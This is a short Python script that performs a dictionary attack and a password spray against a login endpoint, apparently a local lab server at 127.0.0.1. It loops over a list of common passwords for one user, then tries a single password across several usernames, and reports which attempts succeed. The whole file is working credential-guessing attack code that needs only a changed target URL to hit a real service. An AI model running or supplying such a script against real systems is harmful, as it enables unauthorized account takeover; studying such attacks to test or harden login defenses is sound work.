import requests

TARGET = "http://127.0.0.1:8000/login"

COMMON_PASSWORDS = [
    "administrator", "admin", "123456789", "qwerty", "admin123", "password", "password123", "abc123",
    "11111111", "iloveyou", "987654321", "welcome", "welcome123", "letmein", "sunshine123"
]

def dictionary_attack(username: str, passwords=COMMON_PASSWORDS):
    print(f"Starting dictionary attack on '{username}'...")
    for pwd in passwords:
        r = requests.post(TARGET, json={"username": username, "password": pwd})
        status = "SUCCESS" if r.status_code == 200 else "failed"
        print(f" trying '{pwd}' -> {status}")
        if r.status_code == 200:
            print(f"Password found: {pwd}")
            break

def password_spray(usernames: list[str], password="password1"):
    print(f"Starting password spray with '{password}'...")
    for u in usernames:
        r = requests.post(TARGET, json={"username": u, "password": password})
        print(f" {u} -> {'SUCCESS' if r.status_code == 200 else 'failed'}")

if __name__ == "__main__":
    dictionary_attack("alice")
    password_spray(["alice", "bob", "carol", "dave"])